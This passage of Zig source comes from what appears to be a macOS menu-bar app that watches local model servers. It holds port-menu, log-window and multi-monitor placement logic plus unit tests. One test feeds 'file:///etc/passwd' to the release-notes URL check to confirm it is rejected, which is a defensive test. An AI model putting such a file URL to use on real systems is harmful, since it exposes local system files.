    if (n < out.len and !listed(out[0..n], watched)) {
        out[n] = portEntry(watched, watched, default, listings);
        n += 1;
    }
    return out[0..n];
}

fn portEntry(p: u16, watched: u16, default: u16, listings: []const Listing) PortEntry {
    const listing = for (listings) |l| {
        if (l.port == p) break l;
    } else null;
    return .{
        .port = p,
        .checked = p == watched,
        .listening = listing != null,
        .model = if (listing) |l| l.model else null,
        .models = if (listing) |l| l.models else .answered,
        .removable = p != default,
    };
}

fn listed(entries: []const PortEntry, p: u16) bool {
    for (entries) |e| if (e.port == p) return true;
    return false;
}

pub fn portLabel(buf: []u8, e: PortEntry) []const u8 {
    const what = if (!e.listening) "not running" else if (e.model) |m| m else switch (e.models) {
        .answered => "no model",
        .failed => "not answering",
        .unknown => "…",
    };
    const head = std.fmt.bufPrint(buf, "{d} — ", .{e.port}) catch return "";
    return buf[0 .. head.len + fitNote(buf[head.len..], what, buf.len - head.len).len];
}

// ── Log window ───────────────────────────────────────────────────────────

/// `standard`: the per-port default, the file when the server was not started with `--log-file`.
pub const LogKind = enum { standard, given, off, relative };
pub const LogSource = struct { kind: LogKind, path: []const u8 = "" };

/// Where the server on `port` writes its log. `server_args` are its KERN_PROCARGS2 bytes when a sushi listens
/// there; without them the default file is the answer.
pub fn logSource(buf: []u8, home: []const u8, port: u16, server_args: ?[]const u8) LogSource {
    if (server_args) |args| if (argsLogFile(args)) |v| {
        if (std.mem.eql(u8, v, "off") or std.mem.eql(u8, v, "none")) return .{ .kind = .off };
        const path = std.fmt.bufPrint(buf, "{s}", .{v}) catch return standardLog(buf, home, port);
        return .{ .kind = if (v.len > 0 and v[0] == '/') .given else .relative, .path = path };
    };
    return standardLog(buf, home, port);
}

fn standardLog(buf: []u8, home: []const u8, port: u16) LogSource {
    const path = std.fmt.bufPrint(buf, "{s}/.sushi/logs/sushi-{d}.log", .{ home, port }) catch "";
    return .{ .kind = .standard, .path = path };
}

/// What the log window says in place of text: the file it looked for, or why there is none.
pub fn logNotice(buf: []u8, port: u16, src: LogSource) []const u8 {
    const t = switch (src.kind) {
        .standard => std.fmt.bufPrint(buf, "No log file yet.\n\nLooked for {s}\n\nsushi writes it when it starts. A server started with --log-file logs to that file instead.", .{src.path}),
        .given => std.fmt.bufPrint(buf, "No log file yet.\n\nThe server on port {d} was started with --log-file {s}.", .{ port, src.path }),
        .off => std.fmt.bufPrint(buf, "The server on port {d} was started with --log-file off, so it keeps no log file.", .{port}),
        .relative => std.fmt.bufPrint(buf, "The server on port {d} was started with --log-file {s}, a relative path: sushibar cannot tell which folder it is relative to.", .{ port, src.path }),
    };
    return t catch "No log file.";
}

/// Where the last `max` lines of `text` begin.
pub fn tailStart(text: []const u8, max: usize) usize {
    if (max == 0) return text.len;
    var end = text.len;
    if (end > 0 and text[end - 1] == '\n') end -= 1;
    var seen: usize = 0;
    var i = end;
    while (i > 0) {
        i -= 1;
        if (text[i] == '\n') {
            seen += 1;
            if (seen == max) return i + 1;
        }
    }
    return 0;
}

/// Bytes of `chunk` up to its last newline: a line the server is still writing waits for the rest.
pub fn completeLen(chunk: []const u8) usize {
    return if (std.mem.lastIndexOfScalar(u8, chunk, '\n')) |i| i + 1 else 0;
}

pub fn countLines(text: []const u8) usize {
    return std.mem.count(u8, text, "\n");
}

/// How far into which file (device and inode) the window has read.
pub const Follow = struct { offset: u64 = 0, file: u64 = 0 };
pub const FollowStep = enum { idle, append, reload };

/// A shorter file was truncated and a different one rotated in: both start over.
pub fn followStep(f: Follow, size: u64, file: u64) FollowStep {
    if (file != f.file or size < f.offset) return .reload;
    return if (size > f.offset) .append else .idle;
}

/// How many of the oldest lines to drop once the window holds more than twice `keep`.
pub fn excessLines(shown: usize, keep: usize) usize {
    return if (shown > keep * 2) shown - keep else 0;
}

/// The "New lines" pill: on once lines arrive while the reader is scrolled up, off once they are back at the end.
pub fn newLinesPill(shown: bool, appended: bool, following: bool) bool {
    return !following and (shown or appended);
}

/// The view is following the log while its visible bottom is within a few points of the text's end.
pub fn atBottom(visible_max_y: f64, doc_height: f64) bool {
    return visible_max_y >= doc_height - 24;
}

// ── Multi-monitor display placement ──────────────────────────────────────

/// Where `sushibar` draws in the menu bar: a standard `NSStatusItem` when only one monitor carries a menu bar, or
/// a status-level panel pinned exclusively to the primary monitor when multiple monitors have separate menu bars.
pub const BarMode = enum { status_item, main_window };

pub fn barMode(screen_count: usize, separate_spaces: bool) BarMode {
    return if (screen_count > 1 and separate_spaces) .main_window else .status_item;
}

pub const Rect = struct { x: f64, y: f64, w: f64, h: f64 };

pub const MainBarPlacement = union(enum) {
    /// Placed cleanly left of the leftmost visible right-side menu bar status item.
    placed: Rect,
    /// Menu bar is hidden (auto-hide retracted or full-screen Space) or geometry is empty.
    hidden,
    /// Menu bar is visible, yet the window scan saw no right-side status items (e.g., macOS 27 where
    /// MenuBarAgent composites status items inside the layer-24 strip instead of separate layer-25 windows).
    unplaceable,
};

/// Computes the Cocoa screen frame of the main-monitor-only panel on `main` (`NSScreen.screens[0]`), placed just
/// left of the leftmost existing right-side menu bar status item (`occupied_x` in CG screen coordinates relative to
/// `main.x == 0`) while keeping clear of `aux_right` (MacBook Pro notch area) when present. Returns `.hidden` when
/// the menu bar is hidden, and `.unplaceable` when the menu bar is visible yet exposes no right-side status items
/// (placing blindly at the right edge would cover the clock / Control Center).
pub fn mainBarPlacement(
    main: Rect,
    aux_right: Rect,
    bar_h: f64,
    occupied_x: []const f64,
    item_w: f64,
    bar_visible: bool,
) MainBarPlacement {
    if (!bar_visible or main.w <= 0 or bar_h <= 0 or item_w <= 0) return .hidden;
    const has_notch = aux_right.w > 0;
    const min_zone = if (has_notch) aux_right.x - 1.0 else main.w * 0.25;
    const max_edge = main.w - 8.0;
    var left_edge: ?f64 = null;
    for (occupied_x) |ox| {
        if (ox >= min_zone and ox < max_edge) {
            left_edge = if (left_edge) |cur| @min(cur, ox) else ox;
        }
    }
    const edge = left_edge orelse return .unplaceable;
    var x = edge - item_w - 4.0;
    if (has_notch) {
        const safe_left = aux_right.x + 2.0;
        if (x < safe_left) x = safe_left;
    } else {
        if (x < 0) x = 0;
    }
    if (x + item_w > main.w) x = @max(0.0, main.w - item_w);
    return .{ .placed = .{
        .x = main.x + x,
        .y = main.y + main.h - bar_h,
        .w = item_w,
        .h = bar_h,
    } };
}

pub const BarModeDecision = struct {
    mode: BarMode,
    /// True only when topology wants `.main_window` while currently in `.status_item` and the menu bar is
    /// hidden (so we have not yet seen whether the OS exposes layer-25 status items).
    probe_pending: bool,
};

/// Resolves the active bar mode from display topology (`wants_main_window`) and the latest menu-bar scan.
/// Falls back to `.status_item` whenever a visible bar is `.unplaceable`, stays safely in `.status_item`
/// with `probe_pending = true` if launched/hotplugged while the bar is hidden, and keeps an already-proven
/// `.main_window` hidden across full-screen Spaces.
pub fn resolveBarMode(current: BarMode, wants_main_window: bool, placement: MainBarPlacement) BarModeDecision {
    if (!wants_main_window) return .{ .mode = .status_item, .probe_pending = false };
    return switch (placement) {
        .placed => .{ .mode = .main_window, .probe_pending = false },
        .unplaceable => .{ .mode = .status_item, .probe_pending = false },
        .hidden => switch (current) {
            .main_window => .{ .mode = .main_window, .probe_pending = false },
            .status_item => .{ .mode = .status_item, .probe_pending = true },
        },
    };
}

test "FixedStr: cuts on a UTF-8 codepoint boundary so nsText never sees a split multibyte char" {
    var s: FixedStr(6) = .{};
    // "abc" (3) + "—" (3 bytes E2 80 94) fits exactly in 6 bytes.
    s.set("abc\u{2014}z");
    try std.testing.expectEqualStrings("abc\u{2014}", s.get());
    // "abcd" (4) + "—" (3 bytes): byte 6 lands inside "—", so it backs up to "abcd".
    s.set("abcd\u{2014}z");
    try std.testing.expectEqualStrings("abcd", s.get());
    // Purely shorter string stays intact.
    s.set("ok");
    try std.testing.expectEqualStrings("ok", s.get());
}

test "multimonitor: status_item on one screen or unified Spaces, main_window when multiple displays have separate Spaces" {
    try std.testing.expectEqual(BarMode.status_item, barMode(1, true));
    try std.testing.expectEqual(BarMode.status_item, barMode(1, false));
    try std.testing.expectEqual(BarMode.status_item, barMode(2, false));
    try std.testing.expectEqual(BarMode.status_item, barMode(3, false));
    try std.testing.expectEqual(BarMode.main_window, barMode(2, true));
    try std.testing.expectEqual(BarMode.main_window, barMode(3, true));
}

test "multimonitor: mainBarPlacement places left of status items, respects notch, hides when bar hidden, and rejects empty scan" {
    const ext = Rect{ .x = 0, .y = 0, .w = 2560, .h = 1440 };
    const no_notch = Rect{ .x = 0, .y = 0, .w = 0, .h = 0 };
    const placed = mainBarPlacement(ext, no_notch, 24, &.{ 2400, 2150, 2280 }, 80, true).placed;
    try std.testing.expectEqual(@as(f64, 2150 - 80 - 4), placed.x);
    try std.testing.expectEqual(@as(f64, 1440 - 24), placed.y);
    try std.testing.expectEqual(@as(f64, 80), placed.w);
    try std.testing.expectEqual(@as(f64, 24), placed.h);

    // Mixed left-side and right-side windows ignore left-side windows and place left of the leftmost right-side item.
    const mixed = mainBarPlacement(ext, no_notch, 24, &.{ 120, 2300, 2450 }, 80, true).placed;
    try std.testing.expectEqual(@as(f64, 2300 - 80 - 4), mixed.x);

    // Notched built-in display: clamps right of the notch if status items crowd close to it.
    const mbp = Rect{ .x = 0, .y = 0, .w = 1728, .h = 1117 };
    const aux = Rect{ .x = 956, .y = 1085, .w = 772, .h = 32 };
    const notched = mainBarPlacement(mbp, aux, 33, &.{ 1007, 1593 }, 80, true).placed;
    try std.testing.expectEqual(@as(f64, 958), notched.x);
    try std.testing.expectEqual(@as(f64, 1117 - 33), notched.y);

    // Hidden menu bar (auto-hide / full-screen) or empty geometry returns `.hidden` (not `.unplaceable`).
    try std.testing.expectEqual(MainBarPlacement.hidden, mainBarPlacement(ext, no_notch, 24, &.{2400}, 80, false));
    try std.testing.expectEqual(MainBarPlacement.hidden, mainBarPlacement(ext, no_notch, 24, &.{}, 80, false));
    try std.testing.expectEqual(MainBarPlacement.hidden, mainBarPlacement(.{ .x = 0, .y = 0, .w = 0, .h = 1080 }, no_notch, 24, &.{2400}, 80, true));
    try std.testing.expectEqual(MainBarPlacement.hidden, mainBarPlacement(ext, no_notch, 0, &.{2400}, 80, true));

    // Visible menu bar with zero right-side status items (macOS 27 window scan) returns `.unplaceable`
    // rather than placing over the clock/Control Center.
    const ext1080 = Rect{ .x = 0, .y = 0, .w = 1920, .h = 1080 };
    try std.testing.expectEqual(MainBarPlacement.unplaceable, mainBarPlacement(ext1080, no_notch, 30, &.{}, 80, true));
    // Stray left-side windows (< min_zone) or far-right slivers (>= main.w - 8) also cannot anchor placement.
    try std.testing.expectEqual(MainBarPlacement.unplaceable, mainBarPlacement(ext1080, no_notch, 30, &.{ 16, 400, 1915 }, 80, true));
    try std.testing.expectEqual(MainBarPlacement.unplaceable, mainBarPlacement(mbp, aux, 33, &.{ 200, 900 }, 80, true));
}

test "multimonitor: resolveBarMode falls back to status_item when unplaceable and preserves panel across full-screen" {
    const placed: MainBarPlacement = .{ .placed = .{ .x = 1600, .y = 1050, .w = 80, .h = 30 } };

    // Single display or unified Spaces always uses NSStatusItem with no pending probe.
    for ([_]BarMode{ .status_item, .main_window }) |cur| {
        for ([_]MainBarPlacement{ placed, .hidden, .unplaceable }) |p| {
            const d = resolveBarMode(cur, false, p);
            try std.testing.expectEqual(BarMode.status_item, d.mode);
            try std.testing.expect(!d.probe_pending);
        }
    }

    // macOS 27 desktop launch (multi-display, visible bar, 0 detected status items): stay on NSStatusItem, stop probing.
    const m27 = resolveBarMode(.status_item, true, .unplaceable);
    try std.testing.expectEqual(BarMode.status_item, m27.mode);
    try std.testing.expect(!m27.probe_pending);

    // Launch while main menu bar is hidden (auto-hide / full-screen): stay safely on NSStatusItem and probe once visible.
    const hidden_launch = resolveBarMode(.status_item, true, .hidden);
    try std.testing.expectEqual(BarMode.status_item, hidden_launch.mode);
    try std.testing.expect(hidden_launch.probe_pending);

    // When the menu bar reappears: macOS 26 promotes to `.main_window`; macOS 27 clears `probe_pending` on `.status_item`.
    const m26_promote = resolveBarMode(hidden_launch.mode, true, placed);
    try std.testing.expectEqual(BarMode.main_window, m26_promote.mode);
    try std.testing.expect(!m26_promote.probe_pending);

    const m27_settle = resolveBarMode(hidden_launch.mode, true, .unplaceable);
    try std.testing.expectEqual(BarMode.status_item, m27_settle.mode);
    try std.testing.expect(!m27_settle.probe_pending);

    // Already in `.main_window`: entering full-screen keeps `.main_window` (panel hides); visible `.unplaceable` falls back.
    const fs_hide = resolveBarMode(.main_window, true, .hidden);
    try std.testing.expectEqual(BarMode.main_window, fs_hide.mode);
    try std.testing.expect(!fs_hide.probe_pending);

    const runtime_fallback = resolveBarMode(.main_window, true, .unplaceable);
    try std.testing.expectEqual(BarMode.status_item, runtime_fallback.mode);
    try std.testing.expect(!runtime_fallback.probe_pending);

    // Display detach from `.main_window` -> `.status_item`; re-attach on macOS 26 -> `.main_window`.
    const detach = resolveBarMode(.main_window, false, .hidden);
    try std.testing.expectEqual(BarMode.status_item, detach.mode);
    const reattach = resolveBarMode(detach.mode, true, placed);
    try std.testing.expectEqual(BarMode.main_window, reattach.mode);
}

test "ports: an explicit --port beats the saved one, which beats the default" {
    try std.testing.expectEqual(@as(u16, 18801), choosePort(18801, 18802, 9000));
    try std.testing.expectEqual(@as(u16, 18802), choosePort(null, 18802, 9000));
    try std.testing.expectEqual(@as(u16, 9000), choosePort(null, null, 9000));
}

test "ports: the saved file round-trips the watched port and the added ones, and refuses anything else" {
    var b: [320]u8 = undefined;
    const got = parseSaved(formatSaved(&b, 18802, &.{ 18803, 18804 }, "", false));
    try std.testing.expectEqual(@as(?u16, 18802), got.port);
    try std.testing.expectEqualSlices(u16, &.{ 18803, 18804 }, got.ports.items());
    try std.testing.expectEqualStrings("", got.model());
    for ([_][]const u8{ "", "{}", "not json", "{\"port\":0}", "{\"port\":70000}", "{\"port\":\"x\"}", "{\"port\":-1}" }) |bad| {
        const r = parseSaved(bad);
        try std.testing.expect(r.port == null and r.ports.n == 0);
    }
    try std.testing.expectEqual(@as(?u16, 5), parseSaved("{\"other\":1,\"port\":5}").port);
    // A file from when seconds could be turned off reads as any other, and none writes the key.
    try std.testing.expectEqual(@as(?u16, 5), parseSaved("{\"port\":5,\"ports\":[],\"seconds\":false}").port);
    try std.testing.expect(std.mem.indexOf(u8, formatSaved(&b, 5, &.{}, "", false), "seconds") == null);
}

test "last model: the saved file keeps the model the watched server had loaded, escaped, and old files have none" {
    var b: [320]u8 = undefined;
    const got = parseSaved(formatSaved(&b, 18802, &.{18803}, "Example-Flash-Next-Sushi-STQ-2.75bpw", false));
    try std.testing.expectEqualStrings("Example-Flash-Next-Sushi-STQ-2.75bpw", got.model());
    try std.testing.expectEqual(@as(?u16, 18802), got.port);
    try std.testing.expectEqualSlices(u16, &.{18803}, got.ports.items());
    try std.testing.expectEqualStrings("a\"b\\c", parseSaved(formatSaved(&b, 1, &.{}, "a\"b\\c", false)).model());
    try std.testing.expectEqualStrings("", parseSaved("{\"port\":5,\"ports\":[6]}").model());
    try std.testing.expectEqualStrings("", parseSaved("{\"port\":5}").model());
    try std.testing.expectEqualStrings("", parseSaved("{\"model\":5}").model());
    const long: [max_model + 1]u8 = @splat('m');
    var jb: [max_model + 32]u8 = undefined;
    try std.testing.expectEqualStrings("", parseSaved(try std.fmt.bufPrint(&jb, "{{\"model\":\"{s}\"}}", .{&long})).model());
    try std.testing.expect(std.mem.indexOf(u8, formatSaved(&b, 1, &.{}, "", false), "model") == null);
}

test "lan: the saved file keeps the switch, writes it only when on, and old files read as off" {
    var b: [320]u8 = undefined;
    try std.testing.expectEqual(true, parseSaved(formatSaved(&b, 18802, &.{18803}, "M", true)).lan);
    try std.testing.expect(std.mem.indexOf(u8, formatSaved(&b, 1, &.{}, "", true), "\"lan\":true") != null);
    try std.testing.expectEqual(false, parseSaved(formatSaved(&b, 1, &.{}, "", false)).lan);
    try std.testing.expect(std.mem.indexOf(u8, formatSaved(&b, 1, &.{}, "", false), "lan") == null);
    try std.testing.expectEqual(false, parseSaved("{\"port\":5}").lan);
    try std.testing.expectEqual(false, parseSaved("{\"lan\":false}").lan);
    try std.testing.expectEqual(false, parseSaved("{\"lan\":\"0.0.0.0\"}").lan);
}

test "lan: a loopback bind is this Mac's alone; a wildcard or interface address answers the LAN" {
    try std.testing.expect(!lanBound(.{ .v4 = .{ 127, 0, 0, 1 } }));
    try std.testing.expect(lanBound(.{ .v4 = .{ 0, 0, 0, 0 } }));
    try std.testing.expect(lanBound(.{ .v4 = .{ 192, 168, 1, 5 } }));
    var v6: [16]u8 = @splat(0);
    try std.testing.expect(lanBound(.{ .v6 = v6 }));
    v6[15] = 1;
    try std.testing.expect(!lanBound(.{ .v6 = v6 }));
    v6 = @splat(0);
    v6[15] = 2;
    try std.testing.expect(lanBound(.{ .v6 = v6 }));
    v6 = @splat(0);
    v6[10] = 0xff;
    v6[11] = 0xff;
    v6[12] = 127;
    try std.testing.expect(!lanBound(.{ .v6 = v6 }));
    v6[12] = 100;
    try std.testing.expect(lanBound(.{ .v6 = v6 }));
}

test "last model: Load asks the server for it by the web page's request, Unload names it" {
    var b: [160]u8 = undefined;
    try std.testing.expectEqualStrings("{\"model\":\"Qwen-X\"}", unloadModelBody(&b, "Qwen-X"));
    try std.testing.expectEqualStrings("{\"model\":\"Qwen-X\",\"default\":true}", loadModelBody(&b, "Qwen-X"));
    try std.testing.expectEqualStrings("{\"model\":\"a\\\"b\",\"default\":true}", loadModelBody(&b, "a\"b"));
}

test "ports: a file from before added ports reads as its one watched port" {
    const old = parseSaved("{\"port\":18802}\n");
    try std.testing.expectEqual(@as(?u16, 18802), old.port);
    try std.testing.expectEqual(@as(usize, 0), old.ports.n);
}

test "ports: the added list drops what is not a port, repeats and what overflows" {
    const got = parseSaved("{\"port\":1,\"ports\":[8080,\"x\",0,70000,8080,9090,1.5,null]}");
    try std.testing.expectEqualSlices(u16, &.{ 8080, 9090 }, got.ports.items());
    var many: SavedPorts = .{};
    for (0..max_saved + 4) |i| many.add(@intCast(2000 + i), 12345);
    try std.testing.expectEqual(max_saved, many.n);
    try std.testing.expect(many.has(@intCast(2000 + max_saved + 3)) and !many.has(2000));
    try std.testing.expect(parseSaved("{\"ports\":8080}").ports.n == 0);
}

test "ports: adding dedupes and never saves the default; removing forgets one port" {
    var s: SavedPorts = .{};
    s.add(18802, 12345);
    s.add(18803, 12345);
    s.add(18802, 12345);
    s.add(12345, 12345);
    try std.testing.expectEqualSlices(u16, &.{ 18802, 18803 }, s.items());
    s.remove(18802);
    try std.testing.expectEqualSlices(u16, &.{18803}, s.items());
    s.remove(9);
    try std.testing.expectEqualSlices(u16, &.{18803}, s.items());
}

test "ports: removing the watched port falls back to the default, any other leaves the watch alone" {
    try std.testing.expectEqual(@as(u16, 12345), afterRemove(18802, 18802, 12345));
    try std.testing.expectEqual(@as(u16, 18803), afterRemove(18803, 18802, 12345));
}

test "ports: the default port is the settings file's server.port, else 12345" {
    var arena_state: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena_state.deinit();
    const a = arena_state.allocator();
    try std.testing.expectEqual(@as(u16, 8080), defaultPortOf(a, "{\"server\":{\"port\":8080}}"));
    for ([_][]const u8{ "", "{}", "not json", "{\"server\":{}}", "{\"server\":{\"port\":0}}", "{\"server\":{\"port\":\"80\"}}", "{\"server\":{\"port\":65536}}", "{\"server\":5}" }) |bad|
        try std.testing.expectEqual(default_port, defaultPortOf(a, bad));
}

test "ports: typed text is a port from 1 to 65535" {
    try std.testing.expectEqual(@as(u16, 12345), parsePortText(" 12345\n").?);
    for ([_][]const u8{ "", "0", "65536", "-1", "abc", "12 3", "1.5" }) |bad| try std.testing.expect(parsePortText(bad) == null);
}

test "stop: a server sushibar started goes at once, any other sushi on the port after a confirm" {
    const l = [_]Listener{ .{ .pid = 50, .port = 18802 }, .{ .pid = 60, .port = 18801 } };
    try std.testing.expectEqual(StopPlan{ .now = 77 }, planStop(77, 18801, &l));
    try std.testing.expectEqual(StopPlan{ .confirm = 60 }, planStop(null, 18801, &l));
    try std.testing.expectEqual(StopPlan{ .confirm = 50 }, planStop(null, 18802, &l));
    try std.testing.expectEqual(StopPlan.none, planStop(null, 12345, &l));
    try std.testing.expectEqual(StopPlan.none, planStop(null, 18801, &.{}));
    try std.testing.expectEqual(StopPlan.none, planStop(null, 18801, &.{.{ .pid = 0, .port = 18801 }}));
}

test "exit notes: a wait status reads as an exit code or a signal, and the notes name the port and the cause" {
    try std.testing.expectEqual(Exit{ .code = 1 }, exitOf(1 << 8));
    try std.testing.expectEqual(Exit{ .code = 0 }, exitOf(0));
    try std.testing.expectEqual(Exit{ .signal = 11 }, exitOf(11));
    try std.testing.expectEqual(Exit{ .signal = 9 }, exitOf(9 | 0x80));
    var b: [96]u8 = undefined;
    try std.testing.expectEqualStrings("Port 18801: server did not start (exit 1)", startFailedNote(&b, 18801, .{ .code = 1 }));
    try std.testing.expectEqualStrings("Port 18801: server exited (signal 11)", exitedNote(&b, 18801, .{ .signal = 11 }));
    try std.testing.expectEqualStrings("Port 18801: server stopped at 09:05", stoppedNote(&b, 18801, 9, 5));
    var b2: [96]u8 = undefined;
    var b3: [96]u8 = undefined;
    for ([_][]const u8{ startFailedNote(&b, 65535, .{ .signal = 31 }), exitedNote(&b2, 65535, .{ .signal = 31 }), stoppedNote(&b3, 65535, 23, 59) }) |n|
        try std.testing.expect(n.len <= note_title_max);
}

test "unexpected stop: only an answering server that went away without sushibar stopping it" {
    try std.testing.expect(stoppedUnexpectedly(true, .offline, false, false));
    try std.testing.expect(!stoppedUnexpectedly(false, .offline, false, false));
    try std.testing.expect(!stoppedUnexpectedly(true, .up, false, false));
    try std.testing.expect(!stoppedUnexpectedly(true, .offline, true, false));
    try std.testing.expect(!stoppedUnexpectedly(true, .offline, false, true));
    try std.testing.expect(answering(.up) and answering(.unauthorized) and answering(.metrics_off) and !answering(.offline) and !answering(.silent));
}

test "badge: a state that wants a look marks the icon, a healthy or stopped server does not" {
    try std.testing.expect(badge(.silent, false, false));
    try std.testing.expect(badge(.unauthorized, false, false));
    try std.testing.expect(badge(.offline, true, false));
    try std.testing.expect(badge(.offline, false, true));
    try std.testing.expect(!badge(.offline, false, false));
    try std.testing.expect(!badge(.up, false, false));
    try std.testing.expect(!badge(.metrics_off, false, false));
}

test "release notes: the page the server's check found, else the project's latest release" {
    try std.testing.expectEqualStrings("https://example.test/v9", releaseNotesUrl("https://example.test/v9"));
    try std.testing.expectEqualStrings(releases_url, releaseNotesUrl(""));
    try std.testing.expectEqualStrings(releases_url, releaseNotesUrl("file:///etc/passwd"));
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    const u = (try parseProps(arena.allocator(), "{\"update\":{\"current\":\"1.5.0\",\"url\":\"https://example.test/v1.5.1\"}}")).?;
    try std.testing.expectEqualStrings("https://example.test/v1.5.1", u.url.?);
}

test "port menu: the default first, then the added ports, each with its state; a listener nobody added is not listed" {
    var out: [12]PortEntry = undefined;
    var b: [96]u8 = undefined;
    const l = [_]Listing{ .{ .port = 18802, .pid = 5, .model = "Qwen", .models = .answered }, .{ .port = 12345, .pid = 6, .models = .answered }, .{ .port = 7000, .pid = 7, .models = .answered } };
    const e = portEntries(&out, 12345, 12345, &.{ 18803, 18802 }, &l);
    try std.testing.expectEqual(@as(usize, 3), e.len);
    try std.testing.expectEqual(@as(u16, 12345), e[0].port);
    try std.testing.expectEqualStrings("12345 — no model", portLabel(&b, e[0]));
    try std.testing.expect(e[0].checked and !e[1].checked);
    try std.testing.expectEqualStrings("18803 — not running", portLabel(&b, e[1]));
    try std.testing.expectEqualStrings("18802 — Qwen", portLabel(&b, e[2]));
}

test "port menu: a model id as long as a listing keeps is cut with an ellipsis, never a blank row" {
    var b: [96]u8 = undefined;
    var idb: [96]u8 = @splat('x');
    @memcpy(idb[0..4], "org/");
    const id: []const u8 = &idb;
    const l = portLabel(&b, .{ .port = 18802, .checked = false, .listening = true, .model = id });
    try std.testing.expect(std.mem.startsWith(u8, l, "18802 — org/xxx"));
    try std.testing.expect(std.mem.endsWith(u8, l, "…"));
}

test "port menu: the default port is always listed and never removable, the others are" {
    var out: [12]PortEntry = undefined;
    const none = portEntries(&out, 12345, 12345, &.{}, &.{});
    try std.testing.expectEqual(@as(usize, 1), none.len);
    try std.testing.expect(none[0].checked and !none[0].listening and !none[0].removable);
    const l = [_]Listing{.{ .port = 18802, .pid = 5, .models = .answered }};
    const e = portEntries(&out, 12345, 12345, &.{ 18803, 18802 }, &l);
    try std.testing.expect(!e[0].removable and e[1].removable and e[2].removable);
}

test "port menu: a listener nobody added is not listed, an absent watched port is, and can be dropped" {
    var out: [12]PortEntry = undefined;
    const l = [_]Listing{.{ .port = 7000, .pid = 5, .models = .answered }};
    const e = portEntries(&out, 18801, 12345, &.{}, &l);
    try std.testing.expectEqual(@as(usize, 2), e.len);
    try std.testing.expectEqual(@as(u16, 18801), e[1].port);
    try std.testing.expect(e[1].checked and !e[1].listening and e[1].removable);
}

test "port menu: the watched port can be forgotten even when it was never saved and a sushi listens on it" {
    var out: [12]PortEntry = undefined;
    const l = [_]Listing{.{ .port = 18802, .pid = 5, .models = .answered }};
    const e = portEntries(&out, 18802, 12345, &.{}, &l);
    try std.testing.expectEqual(@as(usize, 2), e.len);
    try std.testing.expect(e[1].port == 18802 and e[1].checked and e[1].listening and e[1].removable);
    const after = portEntries(&out, afterRemove(18802, 18802, 12345), 12345, &.{}, &l);
    try std.testing.expectEqual(@as(usize, 1), after.len);
    try std.testing.expect(after[0].checked and !after[0].removable);
}

test "port menu: forgetting an added port drops it even while a sushi still listens there" {
    var out: [12]PortEntry = undefined;
    const l = [_]Listing{.{ .port = 18802, .pid = 5, .models = .answered }};
    const before = portEntries(&out, 12345, 12345, &.{18802}, &l);
    try std.testing.expectEqual(@as(usize, 2), before.len);
    try std.testing.expect(before[1].listening and before[1].removable);
    const after = portEntries(&out, 12345, 12345, &.{}, &l);
    try std.testing.expectEqual(@as(usize, 1), after.len);
}

test "port menu: a default changed in settings is not listed twice when it was added before" {
    var out: [12]PortEntry = undefined;
    const e = portEntries(&out, 9000, 9000, &.{ 9000, 18803 }, &.{});
    try std.testing.expectEqual(@as(usize, 2), e.len);
    try std.testing.expectEqual(@as(u16, 9000), e[0].port);
    try std.testing.expectEqual(@as(u16, 18803), e[1].port);
}

test "port menu: a models fetch that failed or has not run never reads as no model" {
    var out: [12]PortEntry = undefined;
    var b: [96]u8 = undefined;
    const l = [_]Listing{ .{ .port = 18802, .pid = 5, .models = .failed }, .{ .port = 18803, .pid = 6, .models = .unknown } };
    const e = portEntries(&out, 18801, 12345, &.{ 18802, 18803 }, &l);
    try std.testing.expectEqualStrings("18802 — not answering", portLabel(&b, e[1]));
    try std.testing.expectEqualStrings("18803 — …", portLabel(&b, e[2]));
}

test "note: a failure line is the last update/error line, and a long note is cut with an ellipsis, never dropped" {
    const text = "── sushi 1.5.0 update, 2026-11-03 14:57 UTC\nupdate: disk full\nlater noise\n";
    try std.testing.expectEqualStrings("update: disk full", failureLine(text));
    try std.testing.expectEqualStrings("later noise", failureLine("── header\nlater noise\n"));
    try std.testing.expectEqualStrings("no answer", failureLine("── header\n"));
    var b: [32]u8 = undefined;
    try std.testing.expectEqualStrings("short", fitNote(&b, "short", 20));
    try std.testing.expectEqualStrings("aaaaaaaaaaaaaaaaa…", fitNote(&b, "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa", 20));
    try std.testing.expectEqualStrings("aaaaaaaaaaaaaaaaé…", fitNote(&b, "aaaaaaaaaaaaaaaaéééé", 21));
}

test "header: the server's version shows only when it differs, before the update tail" {
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();
    try std.testing.expectEqualStrings("1.5.0 · server 1.4.1", (try buildHeader(a, .{ .link = .up, .port = 1, .bar_version = "1.5.0", .server_version = "1.4.1" })).version);
    try std.testing.expectEqualStrings("1.5.0", (try buildHeader(a, .{ .link = .up, .port = 1, .bar_version = "1.5.0", .server_version = "1.5.0" })).version);
    const h = try buildHeader(a, .{ .link = .up, .port = 1, .bar_version = "1.5.0", .server_version = "1.4.1", .update_available = true, .latest = "1.5.1" });
    try std.testing.expectEqualStrings("1.5.0 · server 1.4.1 · 1.5.1 available", h.version);
    try std.testing.expectEqualStrings(" · 1.5.1 available", h.version_tail);
}

test "silent: a sushi that listens and does not answer is Not answering, with Stop offered" {
    try std.testing.expectEqualStrings("Not answering", pillFor(.{ .link = .silent, .port = 1 }).label);
    var b: [64]u8 = undefined;
    try std.testing.expectEqualStrings("Port 18801: not answering", statusLine(&b, .{ .link = .silent, .port = 18801, .sushi_listening = true }));
    const t = toggle(.{ .link = .silent, .sushi_listening = true }, false);
    try std.testing.expect(t.action == .stop and t.enabled);
    try std.testing.expect(!enabled(.{ .link = .silent, .sushi_listening = true }).start);
    try std.testing.expect(!openEnabled(.silent));
    try std.testing.expectEqual(Icon.outline, iconFor(.silent, .{ .ready = true }));
}

test "status: the line names the port, and a port held by another program blocks Start" {
    var b: [128]u8 = undefined;
    try std.testing.expectEqualStrings("Port 18801: not running", statusLine(&b, .{ .link = .offline, .port = 18801 }));
    try std.testing.expectEqualStrings("Port 18801: Qwen-X", statusLine(&b, .{ .link = .up, .port = 18801, .model = "Qwen-X" }));
    try std.testing.expectEqualStrings("Port 18801: in use by another program", statusLine(&b, .{ .link = .offline, .port = 18801, .port_taken = true }));
    try std.testing.expectEqual(Enabled{ .start = false, .stop = false }, enabled(.{ .link = .offline, .port_taken = true }));
